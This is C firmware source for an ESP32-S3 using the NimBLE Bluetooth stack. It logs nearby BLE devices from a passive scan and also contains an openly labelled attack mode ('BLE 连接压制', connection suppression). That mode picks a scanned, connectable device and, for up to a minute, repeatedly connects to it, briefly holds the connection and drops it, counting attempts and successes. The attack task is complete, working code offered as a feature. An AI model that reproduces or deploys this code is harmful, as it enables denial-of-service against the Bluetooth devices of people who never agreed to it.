#include "esp32s3_bluetooth_log.h"

#include "esp32s3.h"

#include "esp_timer.h"
#include "freertos/semphr.h"
#include "freertos/task.h"
#include "host/ble_gap.h"
#include "host/ble_hs.h"
#include "host/ble_hs_adv.h"
#include "host/ble_hs_id.h"
#include "host/util/util.h"
#include "nimble/hci_common.h"
#include "nimble/nimble_port.h"
#include "nimble/nimble_port_freertos.h"

#include <stdbool.h>
#include <stdio.h>
#include <string.h>

#define NZ_BLUETOOTH_LOG_DEVICE_CAPACITY 96u
#define NZ_BLUETOOTH_LOG_SIGNAL_TEXT_SIZE 24u
#define NZ_BLUETOOTH_LOG_SCAN_INTERVAL 320u
#define NZ_BLUETOOTH_LOG_SCAN_WINDOW 32u
#define NZ_BLUETOOTH_LOG_ATTACK_MIN_SECONDS 5u
#define NZ_BLUETOOTH_LOG_ATTACK_MAX_SECONDS 60u
#define NZ_BLUETOOTH_LOG_ATTACK_CONNECT_TIMEOUT_MILLISECONDS 1000u
#define NZ_BLUETOOTH_LOG_ATTACK_CONNECT_WAIT_MILLISECONDS 1800u
#define NZ_BLUETOOTH_LOG_ATTACK_HOLD_MILLISECONDS 180u
#define NZ_BLUETOOTH_LOG_ATTACK_FAILURE_DELAY_MILLISECONDS 160u
#define NZ_BLUETOOTH_LOG_ATTACK_DISCONNECT_WAIT_MILLISECONDS 1000u

typedef struct {
    bool in_use;
    bool connectable;
    ble_addr_t address;
    char name[NZ_BLUETOOTH_LOG_NAME_SIZE];
    int8_t rssi;
} nz_bluetooth_log_device_t;

static const char *TAG = "NezhaBT";
static portMUX_TYPE s_bluetooth_log_lock = portMUX_INITIALIZER_UNLOCKED;
static nz_bluetooth_log_device_t s_bluetooth_log_devices[NZ_BLUETOOTH_LOG_DEVICE_CAPACITY];
static size_t s_bluetooth_log_next_eviction;
static uint8_t s_bluetooth_log_own_address[6];
static bool s_bluetooth_log_own_address_valid;
static bool s_bluetooth_log_synced;
static bool s_bluetooth_log_started;
static TaskHandle_t s_bluetooth_log_attack_task;
static SemaphoreHandle_t s_bluetooth_log_attack_connect_semaphore;
static SemaphoreHandle_t s_bluetooth_log_attack_disconnect_semaphore;
static bool s_bluetooth_log_attack_active;
static bool s_bluetooth_log_attack_task_busy;
static bool s_bluetooth_log_attack_stop_requested;
static uint32_t s_bluetooth_log_attack_generation;
static ble_addr_t s_bluetooth_log_attack_target;
static char s_bluetooth_log_attack_target_name[NZ_BLUETOOTH_LOG_NAME_SIZE + 1u];
static uint32_t s_bluetooth_log_attack_ends_milliseconds;
static uint32_t s_bluetooth_log_attack_attempts;
static uint32_t s_bluetooth_log_attack_connections;
static int s_bluetooth_log_attack_connect_status;
static uint16_t s_bluetooth_log_attack_connection_handle;

static uint32_t nz_bluetooth_log_current_time_milliseconds(void) {
    return (uint32_t) (esp_timer_get_time() / 1000);
}

static void nz_bluetooth_log_format_address(const uint8_t address[6], char *text, size_t capacity) {
    (void) snprintf(text,
                    capacity,
                    "%02X:%02X:%02X:%02X:%02X:%02X",
                    (unsigned) address[5],
                    (unsigned) address[4],
                    (unsigned) address[3],
                    (unsigned) address[2],
                    (unsigned) address[1],
                    (unsigned) address[0]);
}

static const char *nz_bluetooth_log_address_type_text(uint8_t type) {
    switch (type) {
        case BLE_ADDR_PUBLIC:
            return "公共";
        case BLE_ADDR_RANDOM:
            return "随机";
        case BLE_ADDR_PUBLIC_ID:
            return "公共身份";
        case BLE_ADDR_RANDOM_ID:
            return "随机身份";
        default:
            return "未知";
    }
}

static void nz_bluetooth_log_emit_device(const nz_bluetooth_log_device_t *device) {
    char address_text[NZ_BLUETOOTH_LOG_ADDRESS_TEXT_SIZE];
    char signal_text[NZ_BLUETOOTH_LOG_SIGNAL_TEXT_SIZE];
    const char *name = device->name[0] != '\0' ? device->name : "未广播";

    nz_bluetooth_log_format_address(device->address.val, address_text, sizeof(address_text));
    if (device->rssi == 127) {
        (void) snprintf(signal_text, sizeof(signal_text), "不可用");
    } else {
        (void) snprintf(signal_text, sizeof(signal_text), "%d dBm", (int) device->rssi);
    }
    ESP_LOGI(TAG,
             "蓝牙设备：地址=%s，地址类型=%s，名称=%s，信号强度=%s",
             address_text,
             nz_bluetooth_log_address_type_text(device->address.type),
             name,
             signal_text);
}

static void nz_bluetooth_log_update_device(const struct ble_gap_disc_desc *disc) {
    struct ble_hs_adv_fields fields;
    nz_bluetooth_log_device_t local_device;
    char name[NZ_BLUETOOTH_LOG_NAME_SIZE];
    bool should_log = false;
    bool connectable = false;
    size_t slot = NZ_BLUETOOTH_LOG_DEVICE_CAPACITY;

    memset(&fields, 0, sizeof(fields));
    memset(name, 0, sizeof(name));
    memset(&local_device, 0, sizeof(local_device));
    connectable = disc->event_type == BLE_HCI_ADV_RPT_EVTYPE_ADV_IND ||
                  disc->event_type == BLE_HCI_ADV_RPT_EVTYPE_DIR_IND;
    if (ble_hs_adv_parse_fields(&fields, disc->data, disc->length_data) == 0 &&
        fields.name != NULL && fields.name_len > 0u) {
        size_t name_length = fields.name_len;

        if (name_length >= sizeof(name)) {
            name_length = sizeof(name) - 1u;
        }
        memcpy(name, fields.name, name_length);
        name[name_length] = '\0';
    }

    portENTER_CRITICAL(&s_bluetooth_log_lock);
    for (size_t index = 0; index < NZ_BLUETOOTH_LOG_DEVICE_CAPACITY; ++index) {
        if (s_bluetooth_log_devices[index].in_use &&
            ble_addr_cmp(&s_bluetooth_log_devices[index].address, &disc->addr) == 0) {
            slot = index;
            break;
        }
    }
    if (slot < NZ_BLUETOOTH_LOG_DEVICE_CAPACITY) {
        nz_bluetooth_log_device_t *device = &s_bluetooth_log_devices[slot];

        if (name[0] != '\0' && strcmp(device->name, name) != 0) {
            memcpy(device->name, name, sizeof(device->name));
            should_log = true;
        }
        if (connectable) {
            device->connectable = true;
        }
        device->rssi = disc->rssi;
    } else {
        for (size_t index = 0; index < NZ_BLUETOOTH_LOG_DEVICE_CAPACITY; ++index) {
            if (!s_bluetooth_log_devices[index].in_use) {
                slot = index;
                break;
            }
        }
        if (slot == NZ_BLUETOOTH_LOG_DEVICE_CAPACITY) {
            slot = s_bluetooth_log_next_eviction;
            s_bluetooth_log_next_eviction =
                (s_bluetooth_log_next_eviction + 1u) % NZ_BLUETOOTH_LOG_DEVICE_CAPACITY;
        }
        memset(&s_bluetooth_log_devices[slot], 0, sizeof(s_bluetooth_log_devices[slot]));
        s_bluetooth_log_devices[slot].in_use = true;
        s_bluetooth_log_devices[slot].connectable = connectable;
        s_bluetooth_log_devices[slot].address = disc->addr;
        s_bluetooth_log_devices[slot].rssi = disc->rssi;
        memcpy(s_bluetooth_log_devices[slot].name, name, sizeof(name));
        should_log = true;
    }
    if (slot < NZ_BLUETOOTH_LOG_DEVICE_CAPACITY) {
        local_device = s_bluetooth_log_devices[slot];
    }
    portEXIT_CRITICAL(&s_bluetooth_log_lock);

    if (should_log && local_device.in_use) {
        nz_bluetooth_log_emit_device(&local_device);
    }
}

static int nz_bluetooth_log_gap_event(struct ble_gap_event *event, void *argument) {
    (void) argument;

    if (event == NULL) {
        return 0;
    }
    if (event->type == BLE_GAP_EVENT_DISC) {
        nz_bluetooth_log_update_device(&event->disc);
    } else if (event->type == BLE_GAP_EVENT_DISC_COMPLETE) {
        ESP_LOGW(TAG, "蓝牙扫描已结束");
    }
    return 0;
}

static int nz_bluetooth_log_attack_gap_event(struct ble_gap_event *event, void *argument) {
    uint32_t generation = (uint32_t) (uintptr_t) argument;
    bool matches = false;

    if (event == NULL) {
        return 0;
    }
    portENTER_CRITICAL(&s_bluetooth_log_lock);
    matches = s_bluetooth_log_attack_task_busy && generation == s_bluetooth_log_attack_generation;
    if (matches && event->type == BLE_GAP_EVENT_CONNECT) {
        s_bluetooth_log_attack_connect_status = event->connect.status;
        s_bluetooth_log_attack_connection_handle = event->connect.conn_handle;
    }
    portEXIT_CRITICAL(&s_bluetooth_log_lock);
    if (!matches) {
        return 0;
    }
    if (event->type == BLE_GAP_EVENT_CONNECT) {
        if (s_bluetooth_log_attack_connect_semaphore != NULL) {
            (void) xSemaphoreGive(s_bluetooth_log_attack_connect_semaphore);
        }
    } else if (event->type == BLE_GAP_EVENT_DISCONNECT) {
        if (s_bluetooth_log_attack_disconnect_semaphore != NULL) {
            (void) xSemaphoreGive(s_bluetooth_log_attack_disconnect_semaphore);
        }
    }
    return 0;
}

static void nz_bluetooth_log_drain_semaphore(SemaphoreHandle_t semaphore) {
    if (semaphore == NULL) {
        return;
    }
    while (xSemaphoreTake(semaphore, 0) == pdTRUE) {
    }
}

static void nz_bluetooth_log_start_scan(void) {
    struct ble_gap_disc_params parameters;
    uint8_t own_address_type = 0;
    int result;

    result = ble_hs_id_infer_auto(0, &own_address_type);
    if (result != 0) {
        ESP_LOGW(TAG, "蓝牙扫描：无法确定本机地址类型：%d", result);
        return;
    }
    memset(&parameters, 0, sizeof(parameters));
    parameters.passive = 1;
    parameters.filter_duplicates = 1;
    parameters.itvl = NZ_BLUETOOTH_LOG_SCAN_INTERVAL;
    parameters.window = NZ_BLUETOOTH_LOG_SCAN_WINDOW;
    result = ble_gap_disc(own_address_type,
                          BLE_HS_FOREVER,
                          &parameters,
                          nz_bluetooth_log_gap_event,
                          NULL);
    if (result == 0) {
        ESP_LOGI(TAG, "蓝牙扫描：已启动（BLE 被动扫描）");
    } else if (result != BLE_HS_EALREADY) {
        ESP_LOGW(TAG, "蓝牙扫描启动失败：%d", result);
    }
}

static void nz_bluetooth_log_on_sync(void) {
    uint8_t own_address[6] = {0};
    uint8_t own_address_type = 0;
    bool own_address_valid = false;
    int result;

    result = ble_hs_util_ensure_addr(0);
    if (result == 0) {
        result = ble_hs_id_infer_auto(0, &own_address_type);
    }
    if (result == 0) {
        result = ble_hs_id_copy_addr(own_address_type, own_address, NULL);
        if (result == 0) {
            own_address_valid = true;
        }
    }
    portENTER_CRITICAL(&s_bluetooth_log_lock);
    s_bluetooth_log_synced = true;
    s_bluetooth_log_own_address_valid = own_address_valid;
    if (own_address_valid) {
        memcpy(s_bluetooth_log_own_address, own_address, sizeof(s_bluetooth_log_own_address));
    }
    portEXIT_CRITICAL(&s_bluetooth_log_lock);
    if (!own_address_valid) {
        ESP_LOGW(TAG, "读取本机蓝牙地址失败：%d", result);
    }
    nz_esp32s3_bluetooth_log_report();
    nz_bluetooth_log_start_scan();
}

static void nz_bluetooth_log_on_reset(int reason) {
    portENTER_CRITICAL(&s_bluetooth_log_lock);
    memset(s_bluetooth_log_devices, 0, sizeof(s_bluetooth_log_devices));
    s_bluetooth_log_next_eviction = 0;
    memset(s_bluetooth_log_own_address, 0, sizeof(s_bluetooth_log_own_address));
    s_bluetooth_log_own_address_valid = false;
    s_bluetooth_log_synced = false;
    if (s_bluetooth_log_attack_active) {
        s_bluetooth_log_attack_stop_requested = true;
    }
    portEXIT_CRITICAL(&s_bluetooth_log_lock);
    ESP_LOGW(TAG, "蓝牙主机已复位：%d", reason);
}

static void nz_bluetooth_log_attack_task(void *argument) {
    (void) argument;

    for (;;) {
        uint32_t generation;
        ble_addr_t target;

        (void) ulTaskNotifyTake(pdTRUE, portMAX_DELAY);
        portENTER_CRITICAL(&s_bluetooth_log_lock);
        generation = s_bluetooth_log_attack_generation;
        target = s_bluetooth_log_attack_target;
        portEXIT_CRITICAL(&s_bluetooth_log_lock);
        (void) ble_gap_disc_cancel();
        vTaskDelay(pdMS_TO_TICKS(60));

        for (;;) {
            uint32_t current_time_milliseconds = nz_bluetooth_log_current_time_milliseconds();
            bool continue_attack;
            uint8_t own_address_type = 0;
            int result;
            int connect_status;
            uint16_t connection_handle;

            portENTER_CRITICAL(&s_bluetooth_log_lock);
            continue_attack =
                s_bluetooth_log_attack_active && !s_bluetooth_log_attack_stop_requested &&
                (int32_t) (current_time_milliseconds - s_bluetooth_log_attack_ends_milliseconds) <
                    0;
            if (continue_attack) {
                ++s_bluetooth_log_attack_attempts;
                s_bluetooth_log_attack_connect_status = -1;
                s_bluetooth_log_attack_connection_handle = 0xFFFFu;
            }
            portEXIT_CRITICAL(&s_bluetooth_log_lock);
            if (!continue_attack) {
                break;
            }

            result = ble_hs_id_infer_auto(0, &own_address_type);
            if (result != 0) {
                ESP_LOGW(TAG, "BLE 连接压制：无法确定本机地址类型：%d", result);
                vTaskDelay(pdMS_TO_TICKS(NZ_BLUETOOTH_LOG_ATTACK_FAILURE_DELAY_MILLISECONDS));
                continue;
            }
            nz_bluetooth_log_drain_semaphore(s_bluetooth_log_attack_connect_semaphore);
            result = ble_gap_connect(own_address_type,
                                     &target,
                                     (int32_t) NZ_BLUETOOTH_LOG_ATTACK_CONNECT_TIMEOUT_MILLISECONDS,
                                     NULL,
                                     nz_bluetooth_log_attack_gap_event,
                                     (void *) (uintptr_t) generation);
            if (result != 0) {
                vTaskDelay(pdMS_TO_TICKS(NZ_BLUETOOTH_LOG_ATTACK_FAILURE_DELAY_MILLISECONDS));
                continue;
            }
            if (xSemaphoreTake(s_bluetooth_log_attack_connect_semaphore,
                               pdMS_TO_TICKS(NZ_BLUETOOTH_LOG_ATTACK_CONNECT_WAIT_MILLISECONDS)) !=
                pdTRUE) {
                (void) ble_gap_conn_cancel();
                (void) xSemaphoreTake(s_bluetooth_log_attack_connect_semaphore, pdMS_TO_TICKS(300));
                vTaskDelay(pdMS_TO_TICKS(NZ_BLUETOOTH_LOG_ATTACK_FAILURE_DELAY_MILLISECONDS));
                continue;
            }
            portENTER_CRITICAL(&s_bluetooth_log_lock);
            connect_status = s_bluetooth_log_attack_connect_status;
            connection_handle = s_bluetooth_log_attack_connection_handle;
            if (connect_status == 0 && connection_handle != 0xFFFFu) {
                ++s_bluetooth_log_attack_connections;
            }
            portEXIT_CRITICAL(&s_bluetooth_log_lock);
            if (connect_status != 0 || connection_handle == 0xFFFFu) {
                vTaskDelay(pdMS_TO_TICKS(NZ_BLUETOOTH_LOG_ATTACK_FAILURE_DELAY_MILLISECONDS));
                continue;
            }

            vTaskDelay(pdMS_TO_TICKS(NZ_BLUETOOTH_LOG_ATTACK_HOLD_MILLISECONDS));
            nz_bluetooth_log_drain_semaphore(s_bluetooth_log_attack_disconnect_semaphore);
            (void) ble_gap_terminate(connection_handle, BLE_ERR_REM_USER_CONN_TERM);
            (void) xSemaphoreTake(
                s_bluetooth_log_attack_disconnect_semaphore,
                pdMS_TO_TICKS(NZ_BLUETOOTH_LOG_ATTACK_DISCONNECT_WAIT_MILLISECONDS));
            vTaskDelay(pdMS_TO_TICKS(80));
        }

        portENTER_CRITICAL(&s_bluetooth_log_lock);
        s_bluetooth_log_attack_active = false;
        s_bluetooth_log_attack_stop_requested = false;
        portEXIT_CRITICAL(&s_bluetooth_log_lock);
        ESP_LOGI(TAG,
                 "BLE 连接压制结束：尝试 %lu 次，成功连接 %lu 次",
                 (unsigned long) s_bluetooth_log_attack_attempts,
                 (unsigned long) s_bluetooth_log_attack_connections);
        nz_bluetooth_log_start_scan();
        portENTER_CRITICAL(&s_bluetooth_log_lock);
        s_bluetooth_log_attack_task_busy = false;
        portEXIT_CRITICAL(&s_bluetooth_log_lock);
        vTaskDelay(pdMS_TO_TICKS(40));
    }
}

static void nz_bluetooth_log_host_task(void *argument) {
    (void) argument;
    nimble_port_run();
    nimble_port_freertos_deinit();
}

size_t nz_esp32s3_bluetooth_log_device_snapshot(nz_bluetooth_log_device_snapshot_t *devices,
                                                size_t capacity) {
    size_t count = 0;

    if (devices == NULL || capacity == 0u) {
        return 0;
    }
    if (capacity > NZ_BLUETOOTH_LOG_SNAPSHOT_DEVICE_LIMIT) {
        capacity = NZ_BLUETOOTH_LOG_SNAPSHOT_DEVICE_LIMIT;
    }
    portENTER_CRITICAL(&s_bluetooth_log_lock);
    for (size_t index = 0; index < NZ_BLUETOOTH_LOG_DEVICE_CAPACITY; ++index) {
        const nz_bluetooth_log_device_t *device = &s_bluetooth_log_devices[index];
        nz_bluetooth_log_device_snapshot_t candidate;
        int signal_strength;
        size_t position;

        if (!device->in_use || !device->connectable) {
            continue;
        }
        memset(&candidate, 0, sizeof(candidate));
        nz_bluetooth_log_format_address(device->address.val,
                                        candidate.address,
                                        sizeof(candidate.address));
        memcpy(candidate.name, device->name, sizeof(device->name));
        candidate.address_type = device->address.type;
        candidate.rssi = device->rssi;
        candidate.connectable = true;
        signal_strength = candidate.rssi == 127 ? -127 : candidate.rssi;
        if (count < capacity) {
            position = count;
            ++count;
        } else {
            if (signal_strength <=
                (devices[capacity - 1u].rssi == 127 ? -127 : devices[capacity - 1u].rssi)) {
                continue;
            }
            position = capacity - 1u;
        }
        while (position > 0u) {
            int previous_signal =
                devices[position - 1u].rssi == 127 ? -127 : devices[position - 1u].rssi;

            if (signal_strength <= previous_signal) {
                break;
            }
            devices[position] = devices[position - 1u];
            --position;
        }
        devices[position] = candidate;
    }
    portEXIT_CRITICAL(&s_bluetooth_log_lock);
    return count;
}

void nz_esp32s3_bluetooth_log_attack_snapshot(nz_bluetooth_log_attack_snapshot_t *snapshot) {
    uint32_t current_time_milliseconds;

    if (snapshot == NULL) {
        return;
    }
    memset(snapshot, 0, sizeof(*snapshot));
    current_time_milliseconds = nz_bluetooth_log_current_time_milliseconds();
    portENTER_CRITICAL(&s_bluetooth_log_lock);
    snapshot->active = s_bluetooth_log_attack_active;
    nz_bluetooth_log_format_address(s_bluetooth_log_attack_target.val,
                                    snapshot->target_address,
                                    sizeof(snapshot->target_address));
    memcpy(snapshot->target_name,
           s_bluetooth_log_attack_target_name,
           sizeof(snapshot->target_name));
    snapshot->target_address_type = s_bluetooth_log_attack_target.type;
    snapshot->attempts = s_bluetooth_log_attack_attempts;
    snapshot->connections = s_bluetooth_log_attack_connections;
    if (snapshot->active &&
        (int32_t) (current_time_milliseconds - s_bluetooth_log_attack_ends_milliseconds) < 0) {
        uint32_t remaining = s_bluetooth_log_attack_ends_milliseconds - current_time_milliseconds;

        snapshot->seconds_left = (remaining + 999u) / 1000u;
    }
    portEXIT_CRITICAL(&s_bluetooth_log_lock);
}

nz_result_t nz_esp32s3_bluetooth_log_start_attack(const char *address,
                                                  unsigned address_type,
                                                  unsigned seconds) {
    nz_mac_address_t parsed_address;
    ble_addr_t target;
    char target_name[NZ_BLUETOOTH_LOG_NAME_SIZE + 1u];
    nz_result_t outcome = NZ_ERR_STATE;

    if (address == NULL || seconds < NZ_BLUETOOTH_LOG_ATTACK_MIN_SECONDS ||
        seconds > NZ_BLUETOOTH_LOG_ATTACK_MAX_SECONDS) {
        return NZ_ERR_INVALID_ARG;
    }
    if (address_type > BLE_ADDR_RANDOM_ID) {
        return NZ_ERR_INVALID_ARG;
    }
    if (!nz_mac_address_parse(address, &parsed_address)) {
        return NZ_ERR_INVALID_MAC_ADDRESS;
    }
    memset(&target, 0, sizeof(target));
    memset(target_name, 0, sizeof(target_name));
    for (size_t index = 0; index < 6u; ++index) {
        target.val[index] = parsed_address.octets[5u - index];
    }
    target.type = (uint8_t) address_type;

    portENTER_CRITICAL(&s_bluetooth_log_lock);
    if (!s_bluetooth_log_synced) {
        outcome = NZ_ERR_STATE;
    } else if (s_bluetooth_log_attack_task == NULL) {
        outcome = NZ_ERR_BACKEND;
    } else if (s_bluetooth_log_attack_task_busy || s_bluetooth_log_attack_active) {
        outcome = NZ_ERR_STATE;
    } else {
        bool found = false;
        bool connectable = false;

        for (size_t index = 0; index < NZ_BLUETOOTH_LOG_DEVICE_CAPACITY; ++index) {
            nz_bluetooth_log_device_t *device = &s_bluetooth_log_devices[index];

            if (device->in_use && ble_addr_cmp(&device->address, &target) == 0) {
                found = true;
                connectable = device->connectable;
                memcpy(target_name, device->name, sizeof(device->name));
                break;
            }
        }
        if (!found) {
            outcome = NZ_ERR_NOT_FOUND;
        } else if (!connectable) {
            outcome = NZ_ERR_INVALID_ARG;
        } else {
            ++s_bluetooth_log_attack_generation;
            if (s_bluetooth_log_attack_generation == 0u) {
                s_bluetooth_log_attack_generation = 1u;
            }
            memset(s_bluetooth_log_attack_target_name,
                   0,
                   sizeof(s_bluetooth_log_attack_target_name));
            memcpy(s_bluetooth_log_attack_target_name,
                   target_name,
                   sizeof(s_bluetooth_log_attack_target_name));
            s_bluetooth_log_attack_target = target;
            s_bluetooth_log_attack_attempts = 0;
            s_bluetooth_log_attack_connections = 0;
            s_bluetooth_log_attack_connect_status = -1;
            s_bluetooth_log_attack_connection_handle = 0xFFFFu;
            s_bluetooth_log_attack_ends_milliseconds =
                nz_bluetooth_log_current_time_milliseconds() + seconds * 1000u;
            s_bluetooth_log_attack_stop_requested = false;
            s_bluetooth_log_attack_active = true;
            s_bluetooth_log_attack_task_busy = true;
            outcome = NZ_OK;
        }
    }
    portEXIT_CRITICAL(&s_bluetooth_log_lock);

    if (outcome == NZ_OK) {
        (void) xTaskNotifyGive(s_bluetooth_log_attack_task);
    }
    return outcome;
}

bool nz_esp32s3_bluetooth_log_stop_attack(void) {
    bool was_active = false;

    portENTER_CRITICAL(&s_bluetooth_log_lock);
    if (s_bluetooth_log_attack_active && !s_bluetooth_log_attack_stop_requested) {
        s_bluetooth_log_attack_stop_requested = true;
        was_active = true;
    }
    portEXIT_CRITICAL(&s_bluetooth_log_lock);
    if (was_active) {
        (void) ble_gap_conn_cancel();
    }
    return was_active;
}

bool nz_esp32s3_bluetooth_log_attack_is_active(void) {
    bool active;

    portENTER_CRITICAL(&s_bluetooth_log_lock);
    active = s_bluetooth_log_attack_active;
    portEXIT_CRITICAL(&s_bluetooth_log_lock);
    return active;
}

void nz_esp32s3_bluetooth_log_report(void) {
    bool synced;
    bool own_address_valid;
    uint8_t own_address[6];
    size_t device_count = 0;

    portENTER_CRITICAL(&s_bluetooth_log_lock);
    synced = s_bluetooth_log_synced;
    own_address_valid = s_bluetooth_log_own_address_valid;
    memcpy(own_address, s_bluetooth_log_own_address, sizeof(own_address));
    for (size_t index = 0; index < NZ_BLUETOOTH_LOG_DEVICE_CAPACITY; ++index) {
        if (s_bluetooth_log_devices[index].in_use) {
            ++device_count;
        }
    }
    portEXIT_CRITICAL(&s_bluetooth_log_lock);
    if (!synced) {
        ESP_LOGI(TAG, "蓝牙扫描：尚未就绪");
        return;
    }
    if (own_address_valid) {
        char address_text[NZ_BLUETOOTH_LOG_ADDRESS_TEXT_SIZE];

        nz_bluetooth_log_format_address(own_address, address_text, sizeof(address_text));
        ESP_LOGI(TAG, "蓝牙地址：本机（BLE）=%s", address_text);
    }
    if (device_count == 0u) {
        ESP_LOGI(TAG, "蓝牙设备：0 个（扫描中）");
        return;
    }
    ESP_LOGI(TAG, "蓝牙设备：%u 个", (unsigned) device_count);
    for (size_t index = 0; index < NZ_BLUETOOTH_LOG_DEVICE_CAPACITY; ++index) {
        nz_bluetooth_log_device_t device;

        portENTER_CRITICAL(&s_bluetooth_log_lock);
        device = s_bluetooth_log_devices[index];
        portEXIT_CRITICAL(&s_bluetooth_log_lock);
        if (device.in_use) {
            nz_bluetooth_log_emit_device(&device);
        }
    }
}

void nz_esp32s3_bluetooth_log_init(void) {
    esp_err_t result;

    if (s_bluetooth_log_started) {
        nz_esp32s3_bluetooth_log_report();
        return;
    }
    memset(s_bluetooth_log_devices, 0, sizeof(s_bluetooth_log_devices));
    s_bluetooth_log_next_eviction = 0;
    ESP_LOGI(TAG, "蓝牙日志：正在初始化 BLE 扫描");
    result = nimble_port_init();
    if (result != ESP_OK) {
        ESP_LOGE(TAG, "蓝牙初始化失败：%s", esp_err_to_name(result));
        return;
    }
    ble_hs_cfg.reset_cb = nz_bluetooth_log_on_reset;
    ble_hs_cfg.sync_cb = nz_bluetooth_log_on_sync;
    s_bluetooth_log_attack_connect_semaphore = xSemaphoreCreateBinary();
    s_bluetooth_log_attack_disconnect_semaphore = xSemaphoreCreateBinary();
    if (s_bluetooth_log_attack_connect_semaphore == NULL ||
        s_bluetooth_log_attack_disconnect_semaphore == NULL) {
        ESP_LOGE(TAG, "BLE 连接压制：无法创建信号量");
    } else if (xTaskCreate(nz_bluetooth_log_attack_task,
                           "nz_ble_attack",
                           4096,
                           NULL,
                           4,
                           &s_bluetooth_log_attack_task) != pdPASS) {
        s_bluetooth_log_attack_task = NULL;
        ESP_LOGE(TAG, "BLE 连接压制：无法创建任务");
    }
    s_bluetooth_log_started = true;
    nimble_port_freertos_init(nz_bluetooth_log_host_task);
}
